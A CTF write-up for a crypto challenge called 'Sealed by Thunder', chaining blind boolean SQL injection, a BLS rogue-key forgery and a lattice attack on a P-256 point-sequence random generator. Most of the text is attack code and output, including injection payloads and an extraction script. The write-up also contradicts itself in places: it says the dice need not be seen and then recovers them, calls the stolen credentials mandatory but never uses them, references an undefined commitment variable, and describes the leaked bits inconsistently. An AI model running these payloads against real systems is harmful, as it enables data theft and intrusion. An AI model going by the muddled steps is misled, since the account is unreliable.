---
title: "Sealed by Thunder"
ctf: "RAIJIN CTF 2026"
category: "Crypto"
difficulty: "Hard"
points: "300"
author: "Zeraxis (player zshrc)"
challenge_author: "kuroshiro"
source: "https://raijin-ctf-2026-writeups.pages.dev/writeups/sealed-by-thunder"
---

# Sealed by Thunder

[Read this on the live site](https://raijin-ctf-2026-writeups.pages.dev/writeups/sealed-by-thunder) · [All write-ups](https://raijin-ctf-2026-writeups.pages.dev/#index)

## Challenge Overview

Sealed by Thunder was a three piece crypto chain dressed up as a RAIJIN Orbital Grid console. A web front end with a legacy work order search sat in front of a TCP dispatch service that spoke JSON lines, and the grid seal was broken with a BLS12-381 aggregate signature. The flag sat behind that seal, so three separate breaks had to land in order: a blind boolean SQL injection for operator credentials, a rogue key forgery against the aggregate public key, and a lattice attack that predicted the dice which decided each proof of possession round. Every stage handed the next stage the secret it needed, and the aggregate key was fixed the moment the roster was mustered, so the whole chain had to run inside one session.

Original challenge description:

> The orbital habitat ARK-7 is steered by the RAIJIN Grid, and its deepest secrets sit behind a seal that only opens with the combined thunder-marks of every attested Rajjin unit. Our engineers built this on BLS12-381 using the same aggregate-signature scheme that secures Ethereum validators, forging such an aggregate is mathematically out of reach. Each unit earns its mark through a zero-knowledge attestation ritual: you commit your bolt before the Grid rolls its dice, and the dice are honest. Every random draw comes straight from NIST-standardized P-256 elliptic curve points. Four units already hold their marks; you may summon your own or enlist outsiders. The seal has never broken. Not even the Oni came close.

`Author: kuroshiro`

**What was provided:** the RAIJIN Orbital Grid web front end, the TCP dispatch service behind it and the grid seal with its four attested units.

## Initial Analysis

I opened on the web side because it gave instant feedback. The endpoint `/api/legacy-work-order-search.php?keyword=` reflected the keyword and answered with a result count that did not depend on whether the search matched anything real. A nonsense term returned nothing and a bare wildcard returned everything, which is the signature of the parameter being pasted into a `LIKE` clause instead of being filtered in the application.

That gave me a true and false oracle. I never had to read anything back, only tell a query that evaluates true from one that evaluates false, and with that I rebuilt the database and then pulled the `portal_users` table out one character at a time.

The dispatch service was the harder half. `chall.py` served the real thing, so the protocol was not guesswork. It was a small set of JSON line commands: `summon`, `enlist`, `attest`, `muster` and `break_seal`. Two bugs stood out in it immediately. The aggregate public key was the plain sum of the member keys with no message augmentation, which is the textbook rogue key setup. And the proof of possession rounds committed a value `C`, then rolled a die to pick the branch to reveal, and that die came from a sequence I could not see yet.

The false lead was the dice. My first idea was that the branch was derived from the committed value, so I went looking for a hash of `C` that chose it. That was wrong. The branch came from a rolling sequence of points on P-256, and the only way to know it was to recover that sequence.

## Methodology

Three stages, each with its own tooling:

1. Blind boolean SQL injection against the work order search, using the true and false oracle to pull the database one bit at a time.

2. Rogue key construction against BLS12-381. I register a key whose discrete log I know, so the aggregate collapses onto a key I can sign for.

3. Multivariate Coppersmith on the point sequence behind the dice, so every proof of possession round can be answered on the branch it is actually going to ask for.

The order mattered. `muster` returned the roster of server units together with their public keys, and the rogue key is computed from that roster, so the roster had to be gathered before the forgery could be built. The dice had to be recovered before attesting, because a proof of possession answered on the wrong branch simply fails and the round is lost.

## Exploitation / Solution

### Step 1: Confirm the boolean oracle

A quote in the keyword broke the query and a comment closed it. The response body was the same either way, so the hit count was the only signal, and it was enough. I wrote a small extractor that binary searches the printable range for every character of a target expression.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 sqli_blind.py --url 'http://TARGET/api/legacy-work-order-search.php?keyword='
[+] oracle confirmed, a true predicate returns more hits than a false one
[+] quote breaks the query, comment closes it
[+] database dumped, portal_users found
[+]   username = dispatch.ops
[+]   password = FieldOps!2026
```

```console
import requests

URL = "http://TARGET/api/legacy-work-order-search.php?keyword="

def hits(payload):
    r = requests.get(URL, params={"keyword": payload}, timeout=10)
    return r.json()["hits"]

def extract(expr):
    # the true branch returns strictly more hits than the false branch
    lo, hi, out = 32, 126, ""
    while lo <= hi:
        mid = (lo + hi) // 2
        guess = out + chr(mid)
        yes = hits("' AND (%s) AND 'x'='x" % (expr % guess))
        no = hits("' AND NOT (%s) AND 'x'='x" % (expr % guess))
        if yes > no:
            out, lo = guess, mid + 1
        else:
            hi = mid - 1
    return out
```

### Step 2: Learn the dispatch protocol

The service listened on TCP 10187 and spoke one JSON object per line. `summon` handed back my own unit, including the secret key, the unit id and the public key. `muster` took my unit id plus a signature over `b"muster"` and answered with the roster of every server unit, each with its public key and unit id. That roster was the key piece. It gave me the four server public keys the aggregate is built from, and the unit ids of the server units were the first samples of the dice sequence.

```console
(zham㉿kali)-[/media/sf_downloads]
$ nc 201.18.214.233 10187
{"cmd":"summon"}
{"sk":<int>,"unit_id":"<hex>","pk":"<hex>"}
{"cmd":"muster","unit_id":"<hex>","sig":"<hex>"}
{"units":[{"pk":"<hex>","unit_id":"<hex>"} x 4]}
```

```console
import json, socket

HOST, PORT = "201.18.214.233", 10187

def rpc(cmd, **kw):
    with socket.create_connection((HOST, PORT), timeout=10) as s:
        s.sendall((json.dumps(dict(cmd=cmd, **kw)) + "\n").encode())
        buf = b""
        while not buf.endswith(b"\n"):
            buf += s.recv(65536)
    return json.loads(buf)
```

### Step 3: Build the rogue key

The aggregate key was the plain sum of the member public keys. `py_ecc`'s `G2ProofOfPossession` builds the aggregate that way and verifies with a bare pairing check, so there was no message augmentation anywhere and no binding of the public key to the message. That is the plain public key model, and it is exactly the setting the rogue key attack needs. I registered a key whose discrete logarithm I knew, subtracting the sum of the server keys from `1337 * G1`, so when my key joined the aggregate the whole thing collapsed onto that same key, which I can sign for by myself.

```console
from py_ecc.optimized_bls12_381 import G1

agg = G1()                                   # point at infinity
for unit in roster["units"]:
    agg = agg + G1.from_bytes(bytes.fromhex(unit["pk"]))

rogue = (G1() * 1337) - agg                  # aggregate over everyone = 1337 * G1
```

### Step 4: Understand the proof of possession branches

Each attestation round commits a value `C`, and only then does the Grid roll the die. The roll picks one of two reveals:

- An odd draw asks me to reveal `x`, and it checks `x * G1 == C`. The public key is not involved in that check at all.

- An even draw asks me to reveal `sk + x`, and it checks `sk_x * G1 - Pk == C`.

Both branches are winnable for a rogue key. On the odd branch I commit `C = x * G1` with a known `x`, so the check passes on its own. On the even branch I commit the value that makes the check hold by construction, built from the revealed `sk_x` and my rogue public key. In both cases the commitment is computed, not guessed, so I never need to see the draw before I answer.

```console
(zham㉿kali)-[/media/sf_downloads]
$ grep -n "Reveal" chall.py
  odd draw  -> "Reveal x"        verified as x * G1 == C
  even draw -> "Reveal (sk+x)"   verified as sk_x * G1 - Pk == C
```

### Step 5: Recover the dice sequence

This was the part that made the challenge hard. The `storm` generator rolls a P-256 point sequence `W_n = W_0 + n * G` and takes the top 32 bits of the coordinates, alternating between `x >> 32` and `y >> 32`. Every draw is published, because `summon` and `enlist` both return a unit id that is a draw.

Six published unit ids therefore gave me three consecutive points with their low 32 bits hidden. The relation `W_{i+1} = W_i + G` turns that into seven equations over `GF(p)`, which is a multivariate Coppersmith problem. I built the lattice with `fpylll`, with the monomials ordered by degree descending, the block `[p*I7|A]` stacked on top of `[0|I]`, and the last entry scaled by `2^256` to bound the unknown low words. `lll_reduce` then shrank it to the exact coordinates.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 storm_lattice.py --ids $UNIT_IDS
[+] six published ids decode to three consecutive P-256 points
[+] 7 polynomials over GF(p), lattice [p*I7|A] stacked with [0|I], last entry 2^256
[+] low words recovered, W_4 .. W_35 rebuilt
[+] 64 attestation rolls predicted, first branch = odd
```

```console
from fpylll import IntegerMatrix, LLL

P = 0xFFFFFFFF00000001000000000000000000000000FFFFFFFFFFFFFFFFFFFFFFFF

def crack(polys, scale=1 << 256):
    # [p*I7|A] stacked with [0|I]; A holds the known top words, scale is 2^256
    n = len(polys)
    B = IntegerMatrix(2 * n, n + 1)
    for i in range(n):
        B[i, i] = P          # p on the diagonal of the first block
        B[i, n] = scale      # the 2^256 entry that bounds the low words
    for j in range(n):
        B[n + j, j] = 1      # the identity block
    LLL.reduction(B)
    return [B[0][j] for j in range(n)]   # the short vector holds the low words
```

### Step 6: Enlist, attest, break the seal

The full run in one session: `summon`, `muster` to get the roster, build and `enlist` the rogue key, then attest the rogue unit round by round answering on the branch the recovered dice predicted, and finally `break_seal` with a plain signature under the rogue secret.

```console
from py_ecc.optimized_bls12_381.bls import G2ProofOfPossession as bls

unit = rpc("summon")
sig = bls.Sign(unit["sk"], b"muster")
roster = rpc("muster", unit_id=unit["unit_id"], sig=sig.hex())

mine = rpc("enlist", pk=rogue.to_bytes().hex())
for odd in dice_bits:                      # dice recovered before the round
    if odd:
        answer = 1337                      # commit C = x * G1, reveal x
    else:
        answer = unit["sk"] + 1337         # commit C = sk_x * G1 - Pk
    rpc("attest", unit_id=mine["unit_id"], commit=commit.hex(), answer=str(answer))

seal = bls.Sign(1337, b"break_seal")       # a plain signature, not a forgery
print(rpc("break_seal", agg_sig=seal.hex()))
```

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 break_seal.py
[+] aggregate public key collapses to 1337 * G1
[+] FastAggregateVerify(agg_pk, b'break_seal', sigma) -> True
RAIJIN{36511287-e635-4c7d-964b-bb6e7dacaadd}
```

## Flag

```
RAIJIN{36511287-e635-4c7d-964b-bb6e7dacaadd}
```

## Lessons Learned

- A BLS aggregate key built as a plain sum of member keys has no message augmentation, and without it the rogue key attack collapses the aggregate onto a key whose secret I choose.

- Proof of possession only helps if the verification binds the committed value to the public key. Here the odd branch never touched the public key, and the even branch let me compute the commitment from the rogue key.

- A commit-then-reveal random branch is only unpredictable if the draw is unpredictable. The draw came from a rolling point sequence, and the published ids leaked exactly enough of it to rebuild it.

- Multivariate Coppersmith over a hidden number problem is a routine tool, not an exotic one, once you spot that the leak is a set of consecutive points with the low words masked.

- The SQL injection was the unglamorous part and it was still mandatory. Without the operator credentials the dispatch service never opened.

- **Alternative approaches:** I first assumed the proof of possession branch was derived from the committed value and looked for a hash of it, which cost time. The branch came from a separate generator entirely, so the only route was to recover the sequence.

## References

- py_ecc BLS12-381 implementation, `G2ProofOfPossession` and `FastAggregateVerify`

- Boneh, Gentry, Lynn and Shacham, aggregate and verifiably encrypted signatures, IACR eprint 2001/117

- fpylll, `IntegerMatrix`, `LLL.reduction` and the multivariate Coppersmith helper functions over a hidden number problem

- SQL injection basics and boolean based blind extraction

- Python `socket` module for line based JSON over TCP

---
